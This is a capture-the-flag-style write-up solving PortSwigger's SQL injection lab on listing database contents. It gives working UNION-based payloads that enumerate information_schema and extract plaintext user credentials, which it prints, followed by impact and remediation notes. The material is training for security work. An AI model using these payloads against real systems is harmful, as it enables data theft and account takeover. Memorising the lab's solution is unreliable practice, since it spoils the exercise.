# \# Lab 2: SQL injection — listing the database contents on non-Oracle databases

# 

# \## Category: SQL Injection

# 

# \## Target

# PortSwigger Web Security Academy

# https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

# 

# \## Vulnerability

# The `category` parameter in the `/filter?category=` GET request is vulnerable

# to SQL injection, allowing an attacker to enumerate database schema and

# extract arbitrary table data via UNION-based injection.

# 

# \## Steps

# 

# 1\. Confirmed injection point by appending a single quote:

# &#x20;  `GET /filter?category=Pets' HTTP/2` → 500 Internal Server Error

# 

# 2\. Determined number of columns using ORDER BY:

# &#x20;  - `ORDER BY 2` → 200 OK

# &#x20;  - `ORDER BY 3` → 500 Internal Server Error

# &#x20;  → Table has 2 columns

# 

# 3\. Confirmed UNION SELECT works:

# &#x20;  `Pets' UNION SELECT NULL,NULL-- -` → 200 OK (empty row returned)

# 

# 4\. Enumerated application tables:

# &#x20;  `Pets' UNION SELECT table\_name,NULL FROM information\_schema.tables

# &#x20;  WHERE table\_schema=current\_schema()-- -`

# &#x20;  → Found table: `users\_krioxn`

# 

# 5\. Enumerated columns of that table:

# &#x20;  `Pets' UNION SELECT column\_name,NULL FROM information\_schema.columns

# &#x20;  WHERE table\_name='users\_krioxn'-- -`

# &#x20;  → Found columns: `username\_fqlcft`, `password\_eoorzx`, `email`

# 

# 6\. Extracted credentials:

# &#x20;  `Pets' UNION SELECT username\_fqlcft, password\_eoorzx FROM users\_krioxn-- -`

# 

# &#x20;  Results:

# &#x20;  | username      | password             |

# &#x20;  |---------------|----------------------|

# &#x20;  | wiener        | n2zte62wyh2tlkkcdp8f |

# &#x20;  | administrator | uufqf7gz4wht1815bdcq |

# &#x20;  | carlos        | 4f50caqk53k67n2n5i52 |

# 

# 7\. Logged in as `administrator` using the extracted password via "My account".

# &#x20;  → Lab status changed to \*\*Solved\*\*.

# 

# \## Impact

# An attacker can extract arbitrary data from the database, including

# usernames and passwords in plaintext, leading to full account takeover

# (including administrative accounts).

# 

# \## Remediation

# \- Use parameterized queries (prepared statements) instead of string

# &#x20; concatenation.

# \- Apply least-privilege database accounts.

# \- Never store passwords in plaintext — use salted hashing (e.g. bcrypt).

# 

# \## Status: Solved ✅

